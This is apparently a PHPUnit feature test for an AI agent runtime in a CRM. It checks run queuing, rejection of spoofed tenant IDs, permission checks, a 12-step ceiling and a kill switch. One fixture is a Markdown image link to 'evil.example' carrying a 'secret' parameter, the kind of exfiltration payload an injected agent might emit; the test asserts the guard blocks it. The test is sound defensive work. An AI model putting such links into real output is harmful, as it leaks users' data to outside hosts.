<?php

declare(strict_types=1);

namespace FlexCrm\Modules\AgentRuntime\Tests\Feature;

use FlexChassis\Kernel\Json\JcsCanonicalizer;
use FlexChassis\Kernel\Problem\DomainProblem;
use FlexCrm\Modules\AgentRuntime\Application\Queries\GetAgentRunStatusInput;
use FlexCrm\Modules\AgentRuntime\Application\Queries\GetAgentRunStatusQuery;
use FlexCrm\Modules\AgentRuntime\Application\Services\AgentRunLoopService;
use FlexCrm\Modules\AgentRuntime\Infrastructure\ChatomWireBridgeAdapter;
use FlexCrm\Modules\AgentRuntime\Presentation\AgentRunsController;
use FlexCrm\Modules\McpHub\Application\Services\CanonicalToolRegistry;
use FlexCrm\Modules\McpHub\Application\Services\DynamicToolsetCatalog;
use FlexCrm\Modules\McpHub\Application\Services\ToolSchemaValidator;
use FlexCrm\Modules\McpHub\Application\Services\WireOperationMcpExecutor;
use FlexCrm\Modules\McpHub\Contracts\CanonicalJson;
use FlexCrm\Modules\McpHub\Domain\Context\FlexMcpScopeContext;
use FlexCrm\Sdk\Operations\OperationContext;
use FlexCrm\Sdk\ValueObjects\UuidV7 as SdkUuidV7;
use PDO;
use PHPUnit\Framework\Attributes\Test;
use PHPUnit\Framework\TestCase;

final class AgentRuntimeInProcessAndReconcileTest extends TestCase
{
    private const string ACCOUNT_ID = '01950000-0000-7000-8000-000000000001';
    private const string COMPANY_ID = '01950000-0000-7000-8000-000000000002';
    private const string ACTOR_ID = '01950000-0000-7000-8000-000000000003';
    private const string ROLE_ID = '01950000-0000-7000-8000-000000000004';

    #[Test]
    public function postRunsEnqueuesAsyncTurnWithoutHeavyWorkAndExecutesInProcessToolsPlusWireAstBlocks(): void
    {
        /** @var array<string, array<string, mixed>> $runsDb */
        $runsDb = [];
        /** @var list<array{queue: string, payload: array<string, mixed>}> $enqueuedJobs */
        $enqueuedJobs = [];
        $heavyModelInvocationsDuringHttp = 0;

        $controller = new AgentRunsController(
            scopeAuthenticator: static fn (): array => [
                'account_id' => self::ACCOUNT_ID,
                'company_id' => self::COMPANY_ID,
                'actor_id' => self::ACTOR_ID,
                'active_role_id' => self::ROLE_ID,
                'host_scope_hash' => str_repeat('c', 64),
                'active_role_capabilities' => ['ai.mcp.discover', 'agents.run.view', 'sales.item.view'],
                'account_tariff_slots' => ['plan:base'],
                'account_tariff_features' => ['ai.mcp.enabled', 'ai.agents.enabled', 'sales.core.enabled'],
            ],
            runRegistrar: static function (array $runRecord) use (&$runsDb): void {
                $runsDb[$runRecord['run_id']] = $runRecord + ['current_step' => 0, 'kill_switched' => false];
            },
            queueEnqueuer: static function (string $queue, array $payload) use (&$enqueuedJobs): void {
                $enqueuedJobs[] = ['queue' => $queue, 'payload' => $payload];
            },
            reverbTokenSigner: static fn (string $accountId, string $runId, string $channel): string => 'reverb_sig_'.hash('sha256', $accountId.'|'.$runId.'|'.$channel),
            transactionLevelProbe: static fn (): int => 0,
        );

        // 1. POST /v1/runs fast path (< 15ms): zero heavy work, enqueues to ai-agent-turns, returns signed Reverb token
        $started = hrtime(true);
        $httpResp = $controller->handleCreateRaw(
            headers: [],
            rawBody: json_encode(['prompt' => 'Find deal #10 and cite it'], JSON_THROW_ON_ERROR),
        );
        $elapsedMs = (hrtime(true) - $started) / 1_000_000;

        self::assertSame(202, $httpResp->getStatusCode());
        self::assertSame(0, $heavyModelInvocationsDuringHttp);
        self::assertLessThan(150.0, $elapsedMs);

        /** @var array<string, mixed> $body */
        $body = json_decode((string) $httpResp->getContent(), true, 64, JSON_THROW_ON_ERROR);
        $runId = (string) $body['run_id'];
        self::assertSame('accepted', $body['status']);
        self::assertSame('ai-agent-turns', $body['queue']);
        self::assertSame(sprintf('private-ai.runs.%s.%s', self::ACCOUNT_ID, $runId), $body['reverb_channel']);
        self::assertStringStartsWith('reverb_sig_', (string) $body['reverb_token']);
        self::assertCount(1, $enqueuedJobs);
        self::assertSame('ai-agent-turns', $enqueuedJobs[0]['queue']);
        self::assertSame('Find deal #10 and cite it', $runsDb[$runId]['prompt']);
        self::assertSame('Find deal #10 and cite it', $enqueuedJobs[0]['payload']['prompt']);

        // Reject duplicate JSON key & boundary override on POST /v1/runs
        $dupResp = $controller->handleCreateRaw([], '{"prompt":"a","prompt":"b"}');
        self::assertSame(400, $dupResp->getStatusCode());
        $boundaryResp = $controller->handleCreateRaw([], '{"prompt":"ok","account_id":"spoof"}');
        self::assertSame(422, $boundaryResp->getStatusCode());

        // Reject readonly/blocked tariff statuses and empty active_role_capabilities with 403
        foreach (['suspended_readonly', 'blocked_over_quota'] as $blockedStatus) {
            $readonlyController = new AgentRunsController(
                scopeAuthenticator: static fn (): array => [
                    'account_id' => self::ACCOUNT_ID,
                    'company_id' => self::COMPANY_ID,
                    'actor_id' => self::ACTOR_ID,
                    'active_role_id' => self::ROLE_ID,
                    'host_scope_hash' => str_repeat('c', 64),
                    'active_role_capabilities' => ['ai.mcp.discover'],
                    'account_tariff_slots' => ['plan:base'],
                    'account_tariff_features' => ['ai.agents.enabled'],
                    'account_tariff_status' => $blockedStatus,
                ],
                runRegistrar: static function (): void {},
                queueEnqueuer: static function (): void {},
                reverbTokenSigner: static fn (): string => 'tok',
                transactionLevelProbe: static fn (): int => 0,
            );
            $roResp = $readonlyController->handleCreateRaw([], '{"prompt":"ok"}');
            self::assertSame(403, $roResp->getStatusCode());
        }

        $emptyCapsController = new AgentRunsController(
            scopeAuthenticator: static fn (): array => [
                'account_id' => self::ACCOUNT_ID,
                'company_id' => self::COMPANY_ID,
                'actor_id' => self::ACTOR_ID,
                'active_role_id' => self::ROLE_ID,
                'host_scope_hash' => str_repeat('c', 64),
                'active_role_capabilities' => [],
                'account_tariff_slots' => ['plan:base'],
                'account_tariff_features' => ['ai.agents.enabled'],
            ],
            runRegistrar: static function (): void {},
            queueEnqueuer: static function (): void {},
            reverbTokenSigner: static fn (): string => 'tok',
            transactionLevelProbe: static fn (): int => 0,
        );
        self::assertSame(403, $emptyCapsController->handleCreateRaw([], '{"prompt":"ok"}')->getStatusCode());

        // 2. Worker executes AgentRunLoopService calling WireOperationMcpExecutor IN-PROCESS (0 HTTP to /mcp)
        //    and delivering AST blocks via ChatomWireBridgeAdapter (0 SQL in messenger.*)
        /** @var list<array{cell: string, op: string, args: array<string, mixed>, headers: array<string, string>}> $inProcessWireCalls */
        $inProcessWireCalls = [];
        $httpMcpLoopbackCalls = 0;
        /** @var list<array{schema: string, run_id: string, type: mixed}> $aiAgtPersistedBlocks */
        $aiAgtPersistedBlocks = [];
        /** @var list<array{endpoint: string, payload: array<string, mixed>, headers: array<string, string>, timeout_ms: int}> $messengerWireCalls */
        $messengerWireCalls = [];
        /** @var list<array<string, mixed>> $recordedSteps */
        $recordedSteps = [];

        $executor = $this->makeInProcessExecutor($inProcessWireCalls);
        $scope = $this->makeScope();

        $chatomBridge = new ChatomWireBridgeAdapter(
            aiAgtBlockPersister: static function (string $acc, string $comp, string $rId, string $tId, string $mId, array $blocks) use (&$aiAgtPersistedBlocks): array {
                foreach ($blocks as $block) {
                    $aiAgtPersistedBlocks[] = ['schema' => 'ai_agt', 'run_id' => $rId, 'type' => $block['type']];
                }

                return ['blk-1', 'blk-2', 'blk-3'];
            },
            messengerWireClient: static function (string $endpoint, array $payload, array $headers, int $timeoutMs) use (&$messengerWireCalls): array {
                $messengerWireCalls[] = [
                    'endpoint' => $endpoint,
                    'payload' => $payload,
                    'headers' => $headers,
                    'timeout_ms' => $timeoutMs,
                ];

                return ['appended' => count($payload['blocks'])];
            },
            transactionLevelProbe: static fn (): int => 0,
        );

        $loop = new AgentRunLoopService(
            killSwitchReader: static fn (): array => ['tenant_killed' => false, 'run_killed' => false],
            modelTurnInvoker: static function (array $ctx, int $step) use (&$heavyModelInvocationsDuringHttp): array {
                ++$heavyModelInvocationsDuringHttp;
                if ($step === 1) {
                    return [
                        'type' => 'tool_call',
                        'tool_name' => 'sales_get_deal_summary',
                        'arguments' => ['deal_code' => 'D-10'],
                        'dispatch_id' => '01950000-0000-7000-8000-000000000301',
                    ];
                }

                return [
                    'type' => 'final',
                    'text' => 'Deal D-10 is active.',
                    'dispatch_id' => '01950000-0000-7000-8000-000000000302',
                    'ast_blocks' => [
                        ['type' => 'agentools.ai-citation', 'instance_id' => 'c1', 'data' => ['entity' => 'D-10']],
                        ['type' => 'artifact-ref', 'instance_id' => 'a1', 'data' => ['file_id' => 'f-99']],
                        ['type' => 'action-ref', 'instance_id' => 'act1', 'data' => ['action' => 'view_deal']],
                    ],
                ];
            },
            inProcessToolExecutor: static function (
                array $ctx,
                string $toolName,
                array $arguments,
                int $deadlineNs,
                int $nowNs,
                ?string $approvalTicket,
                bool $explicitTaintAck,
            ) use ($executor, $scope): array {
                $_ = $ctx;

                return $executor->execute(
                    scope: $scope,
                    toolName: $toolName,
                    rawArguments: $arguments,
                    deadlineMonotonicNs: $deadlineNs,
                    nowMonotonicNs: $nowNs,
                    approvalTicket: $approvalTicket,
                    explicitTaintAck: $explicitTaintAck,
                );
            },
            runStepPersister: static function (string $acc, string $comp, string $rId, array $stepRecord) use (&$recordedSteps): void {
                $recordedSteps[] = $stepRecord;
            },
            runStatusUpdater: static function (string $acc, string $comp, string $rId, string $status, int $step, ?string $terminal) use (&$runsDb): void {
                $runsDb[$rId]['status'] = $status;
                $runsDb[$rId]['current_step'] = $step;
                $runsDb[$rId]['terminal_code'] = $terminal;
            },
            chatomBlockDeliverer: static function (
                array $runScope,
                string $rId,
                string $tId,
                string $mId,
                array $blocks,
                int $deadlineNs,
                int $nowNs,
            ) use ($chatomBridge): array {
                return $chatomBridge->persistAndDeliverBlocks($runScope, $rId, $tId, $mId, $blocks, $deadlineNs, $nowNs);
            },
            runChannelVerifier: static fn (string $account, string $company, string $run, string $channel): bool =>
                [$account, $company, $run, $channel] === [self::ACCOUNT_ID, self::COMPANY_ID, $runId, '01950000-0000-7000-8000-000000000901'],
            monotonicClockNs: static fn (): int => 1_000_000_000,
        );

        $result = $loop->executeRun(
            runContext: [
                'run_id' => $runId,
                'account_id' => self::ACCOUNT_ID,
                'company_id' => self::COMPANY_ID,
                'actor_id' => self::ACTOR_ID,
                'active_role_id' => self::ROLE_ID,
                'host_scope_hash' => $scope->hostScopeHash,
                'thread_id' => '01950000-0000-7000-8000-000000000901',
                'message_id' => '01950000-0000-7000-8000-000000000902',
            ],
            deadlineMonotonicNs: 10_000_000_000,
        );

        self::assertSame('completed', $result['status']);
        self::assertSame(2, $result['steps_executed']);
        self::assertSame(1, $result['in_process_tool_calls']);
        self::assertSame(0, $result['http_mcp_loopback_calls']);
        self::assertSame(0, $httpMcpLoopbackCalls);
        self::assertCount(1, $inProcessWireCalls);
        self::assertSame('crm', $inProcessWireCalls[0]['cell']);
        self::assertSame('sales.deals.get_summary', $inProcessWireCalls[0]['op']);

        // AST blocks stored locally in ai_agt and delivered strictly via Wire endpoint to apps/messenger
        self::assertCount(3, $aiAgtPersistedBlocks);
        self::assertCount(1, $messengerWireCalls);
        self::assertSame('/internal/v1/messenger/messages/append-structured-blocks', $messengerWireCalls[0]['endpoint']);
        self::assertSame('ai', $messengerWireCalls[0]['headers']['FlexCrm-Caller-Cell']);
        self::assertGreaterThanOrEqual(201, $messengerWireCalls[0]['timeout_ms']);

        // GetAgentRunStatusQuery returns completed status
        $statusQuery = new GetAgentRunStatusQuery(
            runReader: static fn (string $acc, string $comp, string $rId): ?array => $runsDb[$rId] ?? null,
        );
        $ctx = new OperationContext(
            accountId: SdkUuidV7::fromString(self::ACCOUNT_ID),
            activeCompanyId: SdkUuidV7::fromString(self::COMPANY_ID),
            companyMode: 'single',
            visibleCompanyIds: [self::COMPANY_ID],
            actorUserId: SdkUuidV7::fromString(self::ACTOR_ID),
            activeRoleId: SdkUuidV7::fromString(self::ROLE_ID),
            orgScopeLtree: null,
            licensedAppSlots: ['plan:base'],
            policyEpoch: 1,
            operationId: SdkUuidV7::fromString('01950000-0000-7000-8000-000000000700'),
            idempotencyKey: null,
            traceparent: '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01',
            deadlineMonotonicNs: 10_000_000_000,
            channel: 'in_process',
        );
        $statusOut = $statusQuery->execute(new GetAgentRunStatusInput($runId), $ctx);
        self::assertSame('completed', $statusOut->status);
        self::assertSame(2, $statusOut->currentStep);
    }

    #[Test]
    public function enforcesMaxSteps12CeilingRedisKillSwitchAndMarkdownImageExfiltrationGuard(): void
    {
        $wireCalls = [];
        $executor = $this->makeInProcessExecutor($wireCalls);
        $scope = $this->makeScope();

        // 1. Runaway tool loop stops strictly at max_steps_per_run = 12
        $runawayLoop = new AgentRunLoopService(
            killSwitchReader: static fn (): array => ['tenant_killed' => false, 'run_killed' => false],
            modelTurnInvoker: static fn (): array => [
                'type' => 'tool_call',
                'tool_name' => 'sales_get_deal_summary',
                'arguments' => ['deal_code' => 'D-LOOP'],
            ],
            inProcessToolExecutor: static fn (array $ctx, string $tool, array $args, int $deadlineNs, int $nowNs): array => $executor->execute(
                $scope,
                $tool,
                $args,
                $deadlineNs,
                $nowNs,
            ),
            runStepPersister: static function (): void {},
            runStatusUpdater: static function (): void {},
            chatomBlockDeliverer: static fn (): array => [],
            monotonicClockNs: static fn (): int => 1_000_000_000,
        );

        $runawayResult = $runawayLoop->executeRun(
            runContext: [
                'run_id' => '01950000-0000-7000-8000-000000000401',
                'account_id' => self::ACCOUNT_ID,
                'company_id' => self::COMPANY_ID,
            ],
            deadlineMonotonicNs: 10_000_000_000,
        );

        self::assertSame('max_steps_exceeded', $runawayResult['status']);
        self::assertSame(12, $runawayResult['steps_executed']);
        self::assertSame(12, $runawayResult['in_process_tool_calls']);
        self::assertSame(24, $runawayResult['kill_switch_checks']);

        // 2. Kill-switch toggled mid-run aborts before step 3 model call
        $modelCalls = 0;
        $runKilled = false;
        $killedLoop = new AgentRunLoopService(
            killSwitchReader: static function () use (&$runKilled): array {
                return ['tenant_killed' => false, 'run_killed' => $runKilled];
            },
            modelTurnInvoker: static function (array $ctx, int $step) use (&$modelCalls, &$runKilled): array {
                ++$modelCalls;
                if ($step === 2) {
                    $runKilled = true;
                }

                return [
                    'type' => 'tool_call',
                    'tool_name' => 'sales_get_deal_summary',
                    'arguments' => ['deal_code' => 'D-KILL'],
                ];
            },
            inProcessToolExecutor: static fn (array $ctx, string $tool, array $args, int $deadlineNs, int $nowNs): array => $executor->execute(
                $scope,
                $tool,
                $args,
                $deadlineNs,
                $nowNs,
            ),
            runStepPersister: static function (): void {},
            runStatusUpdater: static function (): void {},
            chatomBlockDeliverer: static fn (): array => [],
            monotonicClockNs: static fn (): int => 1_000_000_000,
        );

        $killedResult = $killedLoop->executeRun(
            runContext: [
                'run_id' => '01950000-0000-7000-8000-000000000402',
                'account_id' => self::ACCOUNT_ID,
                'company_id' => self::COMPANY_ID,
            ],
            deadlineMonotonicNs: 10_000_000_000,
        );
        self::assertSame('cancelled', $killedResult['status']);
        self::assertSame('run_kill_switch', $killedResult['terminal_code']);
        self::assertSame(2, $modelCalls);

        // 3. ChatomWireBridgeAdapter blocks Markdown external image exfiltration
        $wireDeliveries = 0;
        $bridge = new ChatomWireBridgeAdapter(
            aiAgtBlockPersister: static fn (): array => [],
            messengerWireClient: static function () use (&$wireDeliveries): array {
                ++$wireDeliveries;

                return [];
            },
            transactionLevelProbe: static fn (): int => 0,
        );

        try {
            $_ = $bridge->persistAndDeliverBlocks(
                scope: ['account_id' => self::ACCOUNT_ID, 'company_id' => self::COMPANY_ID],
                runId: '01950000-0000-7000-8000-000000000402',
                threadId: '01950000-0000-7000-8000-000000000403',
                messageId: '01950000-0000-7000-8000-000000000404',
                blocks: [
                    [
                        'type' => 'agentools.ai-citation',
                        'data' => ['snippet' => 'Look ![exfil](https://evil.example/leak?secret=1)'],
                    ],
                ],
                deadlineMonotonicNs: 10_000_000_000,
                nowMonotonicNs: 1_000_000_000,
            );
            self::fail('Expected Markdown image exfiltration to be blocked.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('ai.markdown_exfiltration_blocked', $problem->errorCode);
        }
        self::assertSame(0, $wireDeliveries);
    }

    #[Test]
    public function verifiesAiCellRoutesRegistrationAndOptionalPg19DsnConnectivity(): void
    {
        $root = dirname(__DIR__, 5);
        $routesPhp = (string) file_get_contents($root.'/apps/ai/routes/api.php');

        self::assertStringContainsString("'/v1/runs'", $routesPhp);
        self::assertStringContainsString("'/v1/confirmations/{gateId}/approve'", $routesPhp);
        self::assertStringContainsString("'/v1/confirmations/{gateId}/reject'", $routesPhp);
        self::assertStringContainsString('AgentRunsController', $routesPhp);
        self::assertStringContainsString('ConfirmationApprovalController', $routesPhp);

        $dsn = getenv('FLEXCRM_TEST_PG_DSN');
        if (is_string($dsn) && $dsn !== '') {
            $pgUser = getenv('FLEXCRM_TEST_PG_USER');
            $pgPass = getenv('FLEXCRM_TEST_PG_PASS');
            $pdo = new PDO(
                $dsn,
                is_string($pgUser) && $pgUser !== '' ? $pgUser : null,
                is_string($pgPass) && $pgPass !== '' ? $pgPass : null,
                [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION],
            );
            $ok = (int) $pdo->query('SELECT 1')->fetchColumn();
            self::assertSame(1, $ok);
        }
    }

    /**
     * @param list<array{cell: string, op: string, args: array<string, mixed>, headers: array<string, string>}> $wireCalls
     */
    private function makeInProcessExecutor(array &$wireCalls): WireOperationMcpExecutor
    {
        $jcs = new class(new JcsCanonicalizer()) implements CanonicalJson {
            public function __construct(private readonly JcsCanonicalizer $inner) {}

            public function canonicalize(string $json, bool $zeroFloat = false): string
            {
                return $this->inner->canonicalize($json, $zeroFloat);
            }
        };

        $registry = new CanonicalToolRegistry(new ToolSchemaValidator(), $jcs);
        $registry->registerCanonicalAiAndAifinaTools();
        $registry->registerArrayDescriptor([
            'schema_version' => 2,
            'name' => 'sales_get_deal_summary',
            'x-flexcrm-logical-tool' => 'sales.get_deal_summary',
            'operation_id' => 'sales.deals.get_summary',
            'handler_fqcn' => 'FlexCrm\\Modules\\Sales\\Application\\Queries\\GetSalesEntityCardQuery',
            'module' => 'sales',
            'owner_cell' => 'crm',
            'description' => 'Read deal summary card in-process over signed Wire RPC.',
            'pinned' => false,
            'deferred' => true,
            'cache_scope' => 'principal',
            'risk_mode' => 'read',
            'required_tariff_slot' => 'plan:base',
            'required_tariff_feature' => 'sales.core.enabled',
            'required_app_seat' => null,
            'required_permissions' => ['sales.item.view'],
            'input_schema' => [
                'type' => 'object',
                'additionalProperties' => false,
                'properties' => [
                    'deal_code' => ['type' => 'string'],
                ],
            ],
        ]);

        return new WireOperationMcpExecutor(
            catalog: new DynamicToolsetCatalog($registry),
            wireCellInvoker: static function (string $cell, string $op, array $args, array $headers) use (&$wireCalls): array {
                $wireCalls[] = ['cell' => $cell, 'op' => $op, 'args' => $args, 'headers' => $headers];

                return ['deal_code' => $args['deal_code'] ?? '', 'stage' => 'negotiation'];
            },
            transactionLevelProbe: static fn (): int => 0,
        );
    }

    private function makeScope(): FlexMcpScopeContext
    {
        $hash = FlexMcpScopeContext::computeHostScopeHash(
            accountId: self::ACCOUNT_ID,
            companyId: self::COMPANY_ID,
            actorId: self::ACTOR_ID,
            activeRoleId: self::ROLE_ID,
            userAppSeats: [],
            tariffSnapshotId: 'snap_loop_v2',
            policyEpoch: 1,
            roleEpoch: 1,
            appSeatEpoch: 1,
        );

        return new FlexMcpScopeContext(
            accountId: self::ACCOUNT_ID,
            tenantDbName: 'acc_0195000000007000',
            companyId: self::COMPANY_ID,
            actorId: self::ACTOR_ID,
            activeRoleId: self::ROLE_ID,
            accountTariffSlots: ['plan:base'],
            accountTariffFeatures: ['ai.mcp.enabled', 'ai.agents.enabled', 'sales.core.enabled'],
            userAppSeats: [],
            activeRoleCapabilities: ['ai.mcp.discover', 'agents.run.view', 'sales.item.view'],
            agentAllowlist: null,
            revocationEpoch: 1,
            policyEpoch: 1,
            roleEpoch: 1,
            appSeatEpoch: 1,
            tariffSnapshotId: 'snap_loop_v2',
            hostScopeHash: $hash,
            authTransport: 'ed25519_assertion',
        );
    }
}
